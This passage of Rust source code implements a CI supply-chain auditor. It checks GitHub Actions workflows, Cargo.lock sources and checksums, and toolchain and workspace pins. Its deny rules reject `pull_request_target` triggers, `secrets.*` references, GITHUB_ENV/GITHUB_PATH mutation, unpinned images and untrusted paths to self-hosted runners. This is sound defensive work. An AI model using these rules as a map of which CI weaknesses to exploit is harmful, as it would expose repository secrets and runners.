fn expected_ws_dep_features(dep_name: &str) -> (bool, &'static [&'static str]) {
    match dep_name {
        "bytemuck" => (true, &["derive"]),
        "regex" => (true, &["unicode-case"]),
        "serde" => (true, &["derive"]),
        "serde_json" => (
            true,
            &["arbitrary_precision", "preserve_order", "raw_value"],
        ),
        "zstd" => (false, &["vendored"]),
        _ => (true, &[]),
    }
}

const ALLOWED_SELF_HOSTED_TRIGGERS: [&str; 4] =
    ["push", "schedule", "workflow_dispatch", "workflow_call"];

fn record_workflow_trigger(
    raw_ev: &str,
    name: &str,
    line_no: usize,
    triggers: &mut BTreeSet<String>,
    errs: &mut Vec<String>,
) {
    let ev = raw_ev.trim().to_ascii_lowercase();
    if ev.is_empty() {
        return;
    }
    if ev == "pull_request_target" {
        errs.push(format!(
            "{name}:{line_no}: `pull_request_target` trigger is forbidden"
        ));
    }
    triggers.insert(ev);
}

#[derive(Debug, Default)]
struct WfGraphNode {
    name: String,
    untrusted_trigger: bool,
    disallowed_triggers: Vec<String>,
    untrusted_runner: bool,
    calls: BTreeSet<PathBuf>,
}

#[derive(Debug)]
struct LockPackage {
    line: usize,
    name: Option<String>,
    version: Option<String>,
    source: Option<String>,
    checksum: Option<String>,
}

fn parse_cargo_lock(text: &str, errs: &mut Vec<String>) -> Vec<LockPackage> {
    let mut out: Vec<LockPackage> = Vec::new();
    let mut in_package = false;
    for (idx, raw) in text.lines().enumerate() {
        let line_no = idx + 1;
        let line = strip_toml_comment(raw).trim();
        if line == "[[package]]" {
            out.push(LockPackage {
                line: line_no,
                name: None,
                version: None,
                source: None,
                checksum: None,
            });
            in_package = true;
            continue;
        }
        if line.starts_with('[') {
            in_package = false;
            continue;
        }
        if !in_package {
            continue;
        }
        let Some((key, value)) = line.split_once('=') else {
            continue;
        };
        let key = key.trim();
        if !matches!(key, "name" | "version" | "source" | "checksum") {
            continue;
        }
        let Some(parsed) = unquote_toml_string(value.trim()) else {
            errs.push(format!(
                "Cargo.lock:{line_no}: `{key}` in [[package]] must be a quoted string"
            ));
            continue;
        };
        let Some(pkg) = out.last_mut() else {
            continue;
        };
        let slot = match key {
            "name" => &mut pkg.name,
            "version" => &mut pkg.version,
            "source" => &mut pkg.source,
            _ => &mut pkg.checksum,
        };
        if slot.replace(parsed).is_some() {
            errs.push(format!(
                "Cargo.lock:{line_no}: duplicate `{key}` key in [[package]] entry"
            ));
        }
    }
    out
}

// Cargo.lock git source canonical form: `git+<url>?tag=<tag>#<40-hex>` or `git+<url>?rev=<rev>#<40-hex>`.
fn parse_lock_git_source(src: &str) -> Option<(&str, Option<(&str, &str)>, &str)> {
    let rest = src.strip_prefix("git+")?;
    let (loc, rev) = rest.rsplit_once('#')?;
    let (url, query) = loc.split_once('?')?;
    let (kind, val) = query.split_once('=')?;
    match kind {
        "tag" | "rev" if !val.is_empty() => Some((url, Some((kind, val)), rev)),
        _ => None,
    }
}

fn audit_root_lock(
    root: &Path,
    git_decls: &[(String, Option<String>, Option<String>)],
    errs: &mut Vec<String>,
) {
    let Ok(text) = fs::read_to_string(root.join("Cargo.lock")) else {
        return;
    };
    let pkgs = parse_cargo_lock(&text, errs);
    if pkgs.is_empty() {
        errs.push("Cargo.lock has no [[package]] entries".into());
        return;
    }
    let members: BTreeSet<&str> = EXPECTED_MEMBERS.into_iter().collect();
    let mut seen_members: BTreeSet<String> = BTreeSet::new();
    for pkg in &pkgs {
        let Some(name) = pkg.name.as_deref().filter(|s| !s.is_empty()) else {
            errs.push(format!(
                "Cargo.lock:{}: [[package]] entry missing `name`",
                pkg.line
            ));
            continue;
        };
        let Some(version) = pkg.version.as_deref().filter(|s| !s.is_empty()) else {
            errs.push(format!(
                "Cargo.lock:{}: package `{name}` missing `version`",
                pkg.line
            ));
            continue;
        };
        match pkg.source.as_deref() {
            None => {
                if !members.contains(name) {
                    errs.push(format!(
                        "Cargo.lock:{}: package `{name}` {version} has no source but is not a workspace member (internal patch/path entry forbidden)",
                        pkg.line
                    ));
                } else if !seen_members.insert(name.to_string()) {
                    errs.push(format!(
                        "Cargo.lock:{}: duplicate workspace member entry `{name}`",
                        pkg.line
                    ));
                }
            }
            Some(src) if src == "registry+https://github.com/rust-lang/crates.io-index" => {
                match pkg.checksum.as_deref() {
                    Some(cs) if is_lower_hex_n(cs, 64) => {}
                    Some(cs) => errs.push(format!(
                        "Cargo.lock:{}: package `{name}` {version} has malformed crates.io checksum `{cs}` (expected 64 lowercase hex)",
                        pkg.line
                    )),
                    None => errs.push(format!(
                        "Cargo.lock:{}: package `{name}` {version} has crates.io registry source without `checksum`",
                        pkg.line
                    )),
                }
            }
            Some(src) => {
                let pinned = parse_lock_git_source(src).is_some_and(|(url, query, rev)| {
                    is_lower_hex_40(rev)
                        && git_decls.iter().any(|(dep_url, dep_tag, dep_rev)| {
                            dep_url == url
                                && match query {
                                    Some(("tag", t)) => {
                                        dep_tag.as_deref() == Some(t) && dep_rev.is_none()
                                    }
                                    Some(("rev", r)) => {
                                        dep_rev.as_deref() == Some(r) && dep_tag.is_none()
                                    }
                                    _ => false,
                                }
                        })
                });
                if !pinned {
                    errs.push(format!(
                        "Cargo.lock:{}: package `{name}` {version} has disallowed or unpinned source `{src}` (only crates.io registry or manifest-pinned git tag/rev allowed)",
                        pkg.line
                    ));
                }
            }
        }
    }
    for m in EXPECTED_MEMBERS {
        if !seen_members.contains(m) {
            errs.push(format!("Cargo.lock: missing workspace member entry `{m}`"));
        }
    }
}

fn audit_supply_chain(root: &Path) -> Vec<String> {
    let mut errs = Vec::new();
    let mut visited_local_actions = BTreeSet::new();
    let mut wf_graph: BTreeMap<PathBuf, WfGraphNode> = BTreeMap::new();

    let wf_dir = root.join(".github/workflows");
    let mut wf_files: Vec<PathBuf> = match fs::read_dir(&wf_dir) {
        Ok(rd) => rd
            .flatten()
            .map(|e| e.path())
            .filter(|p| {
                p.is_file()
                    && p.extension()
                        .and_then(|x| x.to_str())
                        .is_some_and(|e| e == "yml" || e == "yaml")
            })
            .collect(),
        Err(e) => {
            errs.push(format!("missing workflows dir: {e}"));
            Vec::new()
        }
    };
    wf_files.sort();
    if wf_files.is_empty() {
        errs.push("no workflow files found".into());
    }

    for wf in &wf_files {
        let name = wf.file_name().unwrap().to_string_lossy().to_string();
        let wf_canon = fs::canonicalize(wf).unwrap_or_else(|_| wf.clone());
        let text = fs::read_to_string(wf).unwrap_or_default();
        let folded_doc = fold_yaml_document_and_audit_secrets(&name, &text, &mut errs);
        let folded_lower = folded_doc.to_ascii_lowercase();
        let mut saw_top_perm = false;
        let mut in_top_perm = false;
        let mut top_contents_read = false;
        let mut in_on_block = false;
        let mut on_event_indent: Option<usize> = None;
        let mut triggers: BTreeSet<String> = BTreeSet::new();
        let mut saw_unparseable_on = false;
        let mut saw_self_hosted = folded_lower.contains("self-hosted");
        let mut saw_dynamic_runs_on = false;
        let mut saw_non_github_hosted_runner = false;
        let mut saw_any_runs_on_or_reusable_call = false;
        let mut runs_on_indent: Option<usize> = None;
        let mut runs_on_block_saw_item = false;
        let mut in_env_block_indent: Option<usize> = None;
        let mut in_block_scalar: Option<(usize, bool)> = None;
        let mut container_or_services_indent: Option<usize> = None;
        let mut pending_step: Option<PendingStep> = None;
        let mut uses_count = 0usize;
        let mut saw_klaw_gov_rev = false;
        let mut klaw_gov_rev: Option<String> = None;
        let mut saw_klaw_gov_supply_chain = false;
        let mut rust_cache_obs: Vec<RustCacheKeyObservation> = Vec::new();
        let mut in_jobs_block = false;
        let mut current_job: Option<String> = None;
        let mut local_wf_calls: BTreeSet<PathBuf> = BTreeSet::new();
        let mut run_ctl = ShellControlState::default();
        let mut block_expr_state = false;
        if folded_lower.contains("pull_request_target") {
            triggers.insert("pull_request_target".into());
        }

        for (idx, raw) in text.lines().enumerate() {
            let line_no = idx + 1;
            if raw.contains('\t') {
                errs.push(format!("{name}:{line_no}: tab indentation is forbidden"));
                continue;
            }
            let indent = raw.len() - raw.trim_start_matches(' ').len();
            if let Some((b_indent, is_run_block)) = in_block_scalar {
                if raw.trim().is_empty() || indent > b_indent {
                    if has_secrets_context_ref_state(raw.trim(), &mut block_expr_state) {
                        errs.push(format!(
                            "{name}:{line_no}: `secrets.*` reference is forbidden in workflows"
                        ));
                    }
                    if is_run_block {
                        audit_ci_run_script_line(
                            &name,
                            line_no,
                            raw,
                            &mut saw_klaw_gov_rev,
                            &mut klaw_gov_rev,
                            &mut saw_klaw_gov_supply_chain,
                            &mut run_ctl,
                            name == "ci.yml",
                            &mut errs,
                        );
                    }
                    continue;
                }
                in_block_scalar = None;
                if is_run_block {
                    flush_unterminated_run_continuation(&name, &mut run_ctl, &mut errs);
                }
            }
            let clean = strip_yaml_comment(raw).trim_end();
            let trimmed = clean.trim();
            if trimmed.is_empty() {
                continue;
            }
            let decoded_line = decode_yaml_double_quoted_line(trimmed);
            if has_secrets_context_ref(trimmed) || has_secrets_context_ref(&decoded_line) {
                errs.push(format!(
                    "{name}:{line_no}: `secrets.*` reference is forbidden in workflows"
                ));
            }
            if trimmed.to_ascii_lowercase().contains("self-hosted")
                || decoded_line.to_ascii_lowercase().contains("self-hosted")
            {
                saw_self_hosted = true;
            }
            if matches!(trimmed, "---" | "...") || trimmed.starts_with('?') {
                errs.push(format!(
                    "{name}:{line_no}: multi-doc or complex-key YAML `{trimmed}` is not allowed"
                ));
                continue;
            }

            if let Some(cs_indent) = container_or_services_indent {
                if indent <= cs_indent {
                    container_or_services_indent = None;
                }
            }
            close_step_if_exited(
                &name,
                name == "ci.yml",
                &mut pending_step,
                &mut rust_cache_obs,
                indent,
                &mut errs,
            );

            if let Some(e_indent) = in_env_block_indent {
                if indent <= e_indent {
                    in_env_block_indent = None;
                }
            }
            if let Some(r_indent) = runs_on_indent {
                if indent <= r_indent {
                    if !runs_on_block_saw_item {
                        saw_non_github_hosted_runner = true;
                    }
                    runs_on_indent = None;
                    runs_on_block_saw_item = false;
                } else {
                    if decoded_line.contains("${{") {
                        saw_dynamic_runs_on = true;
                        saw_non_github_hosted_runner = true;
                    }
                    let item = trimmed.trim_start_matches('-').trim();
                    if item.contains(':') {
                        // `runs-on: { group: ..., labels: ... }` 등 group/labels 블록 매핑은 커스텀/self-hosted 러너 풀이다.
                        runs_on_block_saw_item = true;
                        saw_non_github_hosted_runner = true;
                    } else if !item.is_empty() {
                        runs_on_block_saw_item = true;
                        if !is_allowed_github_hosted_runner_label(item) {
                            saw_non_github_hosted_runner = true;
                        }
                    }
                }
            }
            if indent == 0 {
                in_on_block = false;
                on_event_indent = None;
            }
            if in_top_perm {
                if indent == 0 {
                    in_top_perm = false;
                } else {
                    if trimmed == "contents: read" {
                        top_contents_read = true;
                    } else {
                        errs.push(format!(
                            "{name}:{line_no}: non-minimal permission `{trimmed}`"
                        ));
                    }
                    continue;
                }
            }
            let is_step_dash = trimmed == "-" || trimmed.starts_with("- ");
            if is_step_dash && pending_step.is_none() {
                open_pending_step(indent, clean, &mut pending_step);
                if let Some(ps) = pending_step.as_mut() {
                    ps.job = current_job.clone();
                }
            }
            let mut cur = trimmed;
            while cur == "-" || cur.starts_with("- ") {
                cur = cur[1..].trim();
                if has_yaml_anchor_or_tag(cur) {
                    errs.push(format!(
                        "{name}:{line_no}: YAML anchor/tag `{cur}` is not allowed in workflows"
                    ));
                }
                cur = strip_yaml_node_props(cur);
            }
            if has_yaml_anchor_or_tag(cur) {
                errs.push(format!(
                    "{name}:{line_no}: YAML anchor/tag `{cur}` is not allowed in workflows"
                ));
            }
            cur = strip_yaml_node_props(cur);
            if cur.is_empty() {
                continue;
            }
            if cur.starts_with('*') {
                errs.push(format!(
                    "{name}:{line_no}: YAML alias `{cur}` is not allowed in workflows"
                ));
                continue;
            }

            let mut line_kvs: Vec<(String, String)> = Vec::new();
            let mut starts_block_scalar: Option<bool> = None;
            let on_child_kv_key: Option<String>;
            if cur.starts_with('{') {
                on_child_kv_key = None;
                if is_step_dash {
                    errs.push(format!(
                        "{name}:{line_no}: flow-mapping step `{cur}` is not allowed in workflows"
                    ));
                }
                collect_yaml_flow_kvs(cur, &name, line_no, &mut line_kvs, &mut errs);
            } else if let Some((k, v)) = split_yaml_kv(cur) {
                on_child_kv_key = Some(k.clone());
                let raw_key_part = cur.split(':').next().unwrap_or("").trim();
                if raw_key_part.starts_with('"')
                    || raw_key_part.starts_with('\'')
                    || cur[..cur.find(':').unwrap_or(0)].ends_with(' ')
                {
                    errs.push(format!(
                        "{name}:{line_no}: non-canonical quoted or spaced YAML key `{raw_key_part}` is not allowed"
                    ));
                }
                if k == "<<" {
                    errs.push(format!(
                        "{name}:{line_no}: YAML merge key `<<` is not allowed in workflows"
                    ));
                    continue;
                }
                if has_yaml_anchor_or_tag(cur.split_once(':').map_or("", |(_, rhs)| rhs)) {
                    errs.push(format!(
                        "{name}:{line_no}: YAML anchor/tag on `{k}` value is not allowed"
                    ));
                }
                if v.starts_with('*') {
                    errs.push(format!(
                        "{name}:{line_no}: YAML alias `{v}` is not allowed in workflows"
                    ));
                } else if v.starts_with('{') {
                    if !(indent == 0 && k == "on") {
                        collect_yaml_flow_kvs(&v, &name, line_no, &mut line_kvs, &mut errs);
                    }
                } else if k != "permissions"
                    && k != "uses"
                    && k != "container"
                    && k != "image"
                    && is_yaml_block_scalar_header(&v)
                {
                    if k == "run" && v.starts_with('>') {
                        errs.push(format!(
                            "{name}:{line_no}: folded block-scalar `run: {v}` is forbidden"
                        ));
                    }
                    starts_block_scalar = Some(k == "run");
                }
                line_kvs.insert(0, (k, v));
            } else {
                on_child_kv_key = None;
                if in_on_block {
                    let ev_indent = *on_event_indent.get_or_insert(indent);
                    if indent == ev_indent {
                        let ev = unquote_yaml_scalar(cur);
                        record_workflow_trigger(&ev, &name, line_no, &mut triggers, &mut errs);
                    } else if indent < ev_indent {
                        saw_unparseable_on = true;
                        errs.push(format!(
                            "{name}:{line_no}: inconsistent indentation under `on:` (`{trimmed}`)"
                        ));
                    }
                }
            }

            if in_on_block && indent > 0 {
                if let Some(ref ek) = on_child_kv_key {
                    let ev_indent = *on_event_indent.get_or_insert(indent);
                    if indent == ev_indent {
                        record_workflow_trigger(ek, &name, line_no, &mut triggers, &mut errs);
                    } else if indent < ev_indent {
                        saw_unparseable_on = true;
                        errs.push(format!(
                            "{name}:{line_no}: inconsistent indentation under `on:` (`{trimmed}`)"
                        ));
                    }
                }
            }

            if let Some((fk, _)) = line_kvs.first() {
                if indent == 0 {
                    in_jobs_block = fk == "jobs";
                    current_job = None;
                } else if in_jobs_block && indent == 2 {
                    current_job = Some(fk.clone());
                }
            }
            let line_kvs_for_step = line_kvs.clone();
            let mut checkout_on_line = false;
            let mut rust_cache_on_line = false;
            for (k, v) in line_kvs {
                if indent == 0 && k == "on" {
                    let vt = v.trim();
                    if vt.is_empty() {
                        in_on_block = true;
                        on_event_indent = None;
                    } else if vt.starts_with('[') {
                        in_on_block = false;
                        if !vt.ends_with(']') {
                            saw_unparseable_on = true;
                            errs.push(format!(
                                "{name}:{line_no}: multi-line flow sequence in `on:` is not allowed"
                            ));
                        } else {
                            for item in split_flow_items(&vt[1..vt.len() - 1]) {
                                let ev = unquote_yaml_scalar(item);
                                record_workflow_trigger(
                                    &ev,
                                    &name,
                                    line_no,
                                    &mut triggers,
                                    &mut errs,
                                );
                            }
                        }
                    } else if vt.starts_with('{') {
                        in_on_block = false;
                        if !flow_braces_balanced(vt) {
                            saw_unparseable_on = true;
                            errs.push(format!(
                                "{name}:{line_no}: multi-line or nested-sequence flow mapping in `on:` is not allowed"
                            ));
                        }
                        if vt.len() >= 2 {
                            for item in split_flow_items(&vt[1..vt.len().saturating_sub(1)]) {
                                if let Some((ek, _)) = split_yaml_kv(item) {
                                    record_workflow_trigger(
                                        &ek,
                                        &name,
                                        line_no,
                                        &mut triggers,
                                        &mut errs,
                                    );
                                } else {
                                    saw_unparseable_on = true;
                                }
                            }
                        }
                    } else if is_yaml_block_scalar_header(vt) {
                        in_on_block = false;
                        saw_unparseable_on = true;
                        errs.push(format!(
                            "{name}:{line_no}: block-scalar `on:` is not allowed"
                        ));
                    } else {
                        in_on_block = false;
                        let ev = unquote_yaml_scalar(vt);
                        record_workflow_trigger(&ev, &name, line_no, &mut triggers, &mut errs);
                    }
                }

                if k == "secrets" {
                    errs.push(format!(
                        "{name}:{line_no}: workflow `secrets:` passthrough (`{v}`) is forbidden"
                    ));
                }
                if k == "continue-on-error" && unquote_yaml_scalar(&v) != "false" {
                    errs.push(format!(
                        "{name}:{line_no}: `continue-on-error: {v}` is forbidden"
                    ));
                }
                if k == "if"
                    && matches!(
                        unquote_yaml_scalar(&v).as_str(),
                        "false" | "${{ false }}" | "0"
                    )
                {
                    errs.push(format!(
                        "{name}:{line_no}: unconditional `if: {v}` disablement is forbidden"
                    ));
                }

                if name == "ci.yml" {
                    if k == "working-directory" && !is_repo_root_working_dir(&v) {
                        errs.push(format!(
                            "{name}:{line_no}: non-root `working-directory: {v}` is forbidden in `ci.yml` (prevents `klaw-gov --root .` directory redirection)"
                        ));
                    }
                    if k == "shell" && !is_allowed_ci_shell_spec(&v) {
                        errs.push(format!(
                            "{name}:{line_no}: custom or non-executing `shell: {v}` is forbidden in `ci.yml`"
                        ));
                    }
                    if k == "env" {
                        if v.trim().is_empty() {
                            in_env_block_indent = Some(indent);
                        } else if !v.trim().starts_with('{') {
                            errs.push(format!(
                                "{name}:{line_no}: scalar `env: {v}` is forbidden in `ci.yml`"
                            ));
                        }
                    } else if (in_env_block_indent.is_some() || cur.contains("env:"))
                        && is_sensitive_gate_env_var(&k)
                    {
                        errs.push(format!(
                            "{name}:{line_no}: overriding sensitive environment variable `{k}` via `env:` is forbidden in `ci.yml`"
                        ));
                    }
                    if k == "run"
                        && (decoded_line.to_ascii_lowercase().contains("github_path")
                            || decoded_line.to_ascii_lowercase().contains("github_env"))
                    {
                        errs.push(format!(
                            "{name}:{line_no}: `GITHUB_PATH`/`GITHUB_ENV` mutation is forbidden in `ci.yml`"
                        ));
                    }
                }

                if k == "runs-on" {
                    saw_any_runs_on_or_reusable_call = true;
                    if v.trim().is_empty() {
                        runs_on_indent = Some(indent);
                        runs_on_block_saw_item = false;
                    } else {
                        let runs_norm = decode_yaml_double_quoted_line(&v).to_ascii_lowercase();
                        if runs_norm.contains("self-hosted") {
                            saw_self_hosted = true;
                        }
                        if runs_norm.contains("${{") {
                            saw_dynamic_runs_on = true;
                        }
                        if runs_on_value_has_non_github_hosted_runner(&v) {
                            saw_non_github_hosted_runner = true;
                        }
                    }
                }
                if k == "run" && !is_yaml_block_scalar_header(&v) {
                    if v.trim().is_empty() {
                        errs.push(format!(
                            "{name}:{line_no}: multi-line plain `run:` without `|` literal block header is forbidden"
                        ));
                    } else {
                        let v_dec = decode_yaml_double_quoted_line(&v);
                        let u_run = unquote_yaml_scalar(&v_dec);
                        let mut inline_ctl = ShellControlState {
                            block_content_indent: Some(0),
                            ..Default::default()
                        };
                        for sub_line in u_run.lines() {
                            audit_ci_run_script_line(
                                &name,
                                line_no,
                                sub_line,
                                &mut saw_klaw_gov_rev,
                                &mut klaw_gov_rev,
                                &mut saw_klaw_gov_supply_chain,
                                &mut inline_ctl,
                                name == "ci.yml",
                                &mut errs,
                            );
                        }
                        flush_unterminated_run_continuation(&name, &mut inline_ctl, &mut errs);
                    }
                }

                if k == "permissions" {
                    if indent == 0 && trimmed == "permissions:" && !saw_top_perm {
                        saw_top_perm = true;
                        in_top_perm = true;
                    } else if indent == 0 {
                        errs.push(format!(
                            "{name}:{line_no}: top-level permissions must be block style `permissions: contents: read` (got `{trimmed}`)"
                        ));
                    } else {
                        errs.push(format!(
                            "{name}:{line_no}: job-level permissions override `{trimmed}` is not allowed (top-level `permissions: contents: read` only)"
                        ));
                    }
                } else if k == "uses" {
                    uses_count += 1;
                    let uses_target = unquote_yaml_scalar(&v);
                    if let Some(rel) = uses_target.strip_prefix("./") {
                        if rel.starts_with(".github/workflows/")
                            && matches!(
                                Path::new(rel).extension().and_then(|x| x.to_str()),
                                Some("yml") | Some("yaml")
                            )
                        {
                            saw_any_runs_on_or_reusable_call = true;
                            let canon =
                                fs::canonicalize(root.join(rel)).unwrap_or_else(|_| root.join(rel));
                            local_wf_calls.insert(canon);
                        }
                    } else if let Some((_, after_wf)) =
                        uses_target.split_once("/.github/workflows/")
                    {
                        saw_any_runs_on_or_reusable_call = true;
                        let wf_rel_part = after_wf.split('@').next().unwrap_or(after_wf);
                        let candidate = root.join(".github/workflows").join(wf_rel_part);
                        if candidate.is_file() {
                            let canon = fs::canonicalize(&candidate).unwrap_or(candidate);
                            local_wf_calls.insert(canon);
                        } else {
                            // 외부 저장소 reusable workflow 호출은 내부 러너를 검증할 수 없으므로 비신뢰 러너로 간주한다.
                            saw_non_github_hosted_runner = true;
                        }
                    }
                    let is_checkout = verify_uses_target(
                        root,
                        &name,
                        line_no,
                        &v,
                        &mut visited_local_actions,
                        &mut errs,
                    );
                    if is_checkout {
                        checkout_on_line = true;
                    }
                    if act_is_rust_cache(&uses_target) {
                        rust_cache_on_line = true;
                    }
                } else if k == "container" {
                    if v.is_empty() {
                        container_or_services_indent = Some(indent);
                    } else if !v.starts_with('{') && !is_digest_pinned_image(&v) {
                        errs.push(format!(
                            "{name}:{line_no}: unpinned container/service image `{v}` (expected `@sha256:<64-hex>`)"
                        ));
                    }
                } else if k == "services" && v.is_empty() {
                    container_or_services_indent = Some(indent);
                } else if k == "image"
                    && (container_or_services_indent.is_some() || !v.is_empty())
                    && !is_digest_pinned_image(&v)
                {
                    errs.push(format!(
                        "{name}:{line_no}: unpinned container/service image `{v}` (expected `@sha256:<64-hex>`)"
                    ));
                }
            }

            if rust_cache_on_line {
                match &mut pending_step {
                    Some(ps) => {
                        if ps.rust_cache_uses_line.is_some() {
                            errs.push(format!(
                                "{name}:{line_no}: duplicate `uses:` on `Swatinem/rust-cache` step is forbidden"
                            ));
                        } else {
                            ps.rust_cache_uses_line = Some(line_no);
                        }
                    }
                    None => errs.push(format!(
                        "{name}:{line_no}: `Swatinem/rust-cache` step must be a `-` list entry"
                    )),
                }
            }

            let decoded_cur = decode_yaml_double_quoted_line(cur);
            if let Some(ps) = &mut pending_step {
                observe_step_line(
                    ps,
                    line_no,
                    indent,
                    is_step_dash,
                    clean,
                    &decoded_cur,
                    &line_kvs_for_step,
                    checkout_on_line,
                    &name,
                    &mut errs,
                );
            } else if checkout_on_line {
                errs.push(format!(
                    "{name}:{line_no}: `actions/checkout` step missing `persist-credentials: false`"
                ));
            }

            if let Some(is_run) = starts_block_scalar {
                in_block_scalar = Some((indent, is_run));
                block_expr_state = false;
                run_ctl = ShellControlState::default();
            }
        }

        if runs_on_indent.is_some() && !runs_on_block_saw_item {
            saw_non_github_hosted_runner = true;
        }
        if let Some((_, is_run_block)) = in_block_scalar {
            if is_run_block {
                flush_unterminated_run_continuation(&name, &mut run_ctl, &mut errs);
            }
        }
        finalize_step(
            &name,
            name == "ci.yml",
            &mut pending_step,
            &mut rust_cache_obs,
            &mut errs,
        );
        let mut disallowed_triggers: Vec<String> = triggers
            .iter()
            .filter(|t| !ALLOWED_SELF_HOSTED_TRIGGERS.contains(&t.as_str()))
            .cloned()
            .collect();
        if triggers.is_empty() || saw_unparseable_on {
            disallowed_triggers.push("<missing-or-unparsed-on>".into());
        }
        let has_untrusted_trigger = !disallowed_triggers.is_empty();
        let has_untrusted_runner = name == "gpu-parity.yml"
            || saw_self_hosted
            || saw_dynamic_runs_on
            || saw_non_github_hosted_runner
            || !saw_any_runs_on_or_reusable_call;

        wf_graph.insert(
            wf_canon,
            WfGraphNode {
                name: name.clone(),
                untrusted_trigger: has_untrusted_trigger,
                disallowed_triggers: disallowed_triggers.clone(),
                untrusted_runner: has_untrusted_runner,
                calls: local_wf_calls,
            },
        );

        if !saw_top_perm || !top_contents_read {
            errs.push(format!(
                "{name}: missing top-level `permissions: contents: read`"
            ));
        }
        if uses_count == 0 {
            errs.push(format!("{name}: zero `uses:` steps"));
        }
        if has_untrusted_runner && has_untrusted_trigger {
            errs.push(format!(
                "{name}: self-hosted or dynamic-runner workflow allows only `push`/`schedule`/`workflow_dispatch`/`workflow_call` triggers (disallowed trigger(s): {})",
                disallowed_triggers.join(", ")
            ));
        }
        if name == "ci.yml" {
            if !saw_klaw_gov_rev {
                errs.push(
                    "ci.yml: `klaw-gov` install must be pinned with `--locked` and 40-hex `--rev`"
                        .into(),
                );
            }
            if !saw_klaw_gov_supply_chain {
                errs.push(
                    "ci.yml: governance job must invoke `klaw-gov supply-chain-check`".into(),
                );
            }
            if let Some(rev) = klaw_gov_rev.as_deref() {
                let expected_key = format!("klaw-gov-{}", &rev[..12]);
                let mut saw_governance_cache_step = false;
                for obs in &rust_cache_obs {
                    let job = obs.job.as_deref().unwrap_or("<unknown>");
                    let is_governance = obs.job.as_deref() == Some("governance");
                    if is_governance {
                        saw_governance_cache_step = true;
                    }
                    if obs.malformed {
                        errs.push(format!(
                            "ci.yml:{}: `Swatinem/rust-cache` step in job `{job}` has malformed `with.key` mapping (expected `with.key: {expected_key}`)",
                            obs.uses_line
                        ));
                        continue;
                    }
                    if is_governance {
                        match obs.keys.as_slice() {
                            [(_, key)] if key == &expected_key => {}
                            [(line, key)] => errs.push(format!(
                                "ci.yml:{line}: governance job `Swatinem/rust-cache` `with.key` must equal the `klaw-gov` `--rev` 12-char prefix (`{expected_key}`), got `{key}`"
                            )),
                            [] => errs.push(format!(
                                "ci.yml:{}: governance job `Swatinem/rust-cache` step must set `with.key: {expected_key}`",
                                obs.uses_line
                            )),
                            many => errs.push(format!(
                                "ci.yml:{}: duplicate `with.key` on governance job `Swatinem/rust-cache` step is forbidden ({} values)",
                                obs.uses_line,
                                many.len()
                            )),
                        }
                    }
                }
                if !saw_governance_cache_step {
                    errs.push(format!(
                        "ci.yml: governance job must include a `Swatinem/rust-cache` step with `with.key: {expected_key}`"
                    ));
                }
            }
        }
    }

    // 비신뢰 트리거(`pull_request`, `pull_request_target`, `workflow_run`, `issue_comment` 등 허용 목록 외 트리거)
    // 워크플로가 로컬 reusable workflow(`uses: ./.github/workflows/*.yml`)를 통해
    // self-hosted/dynamic 러너에 도달하는 호출 그래프를 차단한다.
    for (start_path, start_node) in &wf_graph {
        if !start_node.untrusted_trigger {
            continue;
        }
        let trigger_desc = start_node.disallowed_triggers.join(", ");
        let mut seen: BTreeSet<PathBuf> = BTreeSet::new();
        let mut stack: Vec<PathBuf> = vec![start_path.clone()];
        seen.insert(start_path.clone());
        while let Some(cur_path) = stack.pop() {
            let Some(cur_node) = wf_graph.get(&cur_path) else {
                continue;
            };
            for callee in &cur_node.calls {
                if !seen.insert(callee.clone()) {
                    continue;
                }
                let callee_node = wf_graph.get(callee);
                let callee_name = callee_node.map(|n| n.name.clone()).unwrap_or_else(|| {
                    callee
                        .file_name()
                        .map(|x| x.to_string_lossy().to_string())
                        .unwrap_or_default()
                });
                if callee_node.is_some_and(|n| n.untrusted_runner) {
                    errs.push(format!(
                        "{}: untrusted/PR-triggered workflow calls self-hosted or dynamic-runner reusable workflow `{callee_name}` (disallowed trigger(s): {trigger_desc})",
                        cur_node.name
                    ));
                }
                if callee_node.is_some() {
                    stack.push(callee.clone());
                }
            }
        }
    }

    let dep_path = root.join(".github/dependabot.yml");
    match fs::read_to_string(&dep_path) {
        Ok(dep) => audit_dependabot(&dep, &mut errs),
        Err(_) => errs.push("missing .github/dependabot.yml".into()),
    }

    audit_cargo_config(&root.join(".cargo/config"), ".cargo/config", &mut errs);
    audit_cargo_config(
        &root.join(".cargo/config.toml"),
        ".cargo/config.toml",
        &mut errs,
    );

    if !root.join("Cargo.lock").is_file() {
        errs.push("missing root Cargo.lock".into());
    }
    let tc_text = fs::read_to_string(root.join("rust-toolchain.toml")).unwrap_or_default();
    let tc_doc = parse_toml_doc(&tc_text);
    for pe in &tc_doc.parse_errors {
        errs.push(format!("rust-toolchain.toml parse error: {pe}"));
    }
    let tc_ok = match doc_values(&tc_doc, &["toolchain", "channel"]).as_slice() {
        [raw] => unquote_toml_string(raw).as_deref() == Some("1.100.1"),
        _ => false,
    };
    if !tc_ok {
        errs.push("rust-toolchain.toml must pin `channel = \"1.100.1\"`".into());
    }

    let root_toml = fs::read_to_string(root.join("Cargo.toml")).unwrap_or_default();
    let root_doc = parse_toml_doc(&root_toml);
    for pe in &root_doc.parse_errors {
        errs.push(format!("root Cargo.toml TOML parse error: {pe}"));
    }
    let ws_members_ok = match doc_values(&root_doc, &["workspace", "members"]).as_slice() {
        [raw] => parse_toml_string_array(raw).as_deref() == Some(&["crates/*".to_string()][..]),
        _ => false,
    };
    if !ws_members_ok {
        errs.push(
            "root Cargo.toml must pin exact `members = [\"crates/*\"]` in [workspace]".into(),
        );
    }
    if doc_has_header(&root_doc, &["workspace", "exclude"])
        || root_doc.entries.iter().any(|e| {
            e.full_path.len() >= 2
                && e.full_path[0] == "workspace"
                && matches!(e.full_path[1].as_str(), "exclude" | "default-members")
        })
    {
        errs.push(
            "root Cargo.toml `[workspace]` must not declare `exclude` or `default-members`".into(),
        );
    }
    if doc_values(&root_doc, &["workspace", "resolver"])
        .first()
        .and_then(|v| unquote_toml_string(v))
        .as_deref()
        != Some("2")
    {
        errs.push("root Cargo.toml missing `resolver = \"2\"` in [workspace]".into());
    }
    if !doc_has_header(&root_doc, &["workspace", "dependencies"]) {
        errs.push("root Cargo.toml missing `[workspace.dependencies]`".into());
    }
    if !doc_has_header(&root_doc, &["profile", "release"]) {
        errs.push("root Cargo.toml missing `[profile.release]`".into());
    }
    for key in ["overflow-checks", "debug-assertions"] {
        let vals = doc_values(&root_doc, &["profile", "release", key]);
        match vals.as_slice() {
            ["true"] => {}
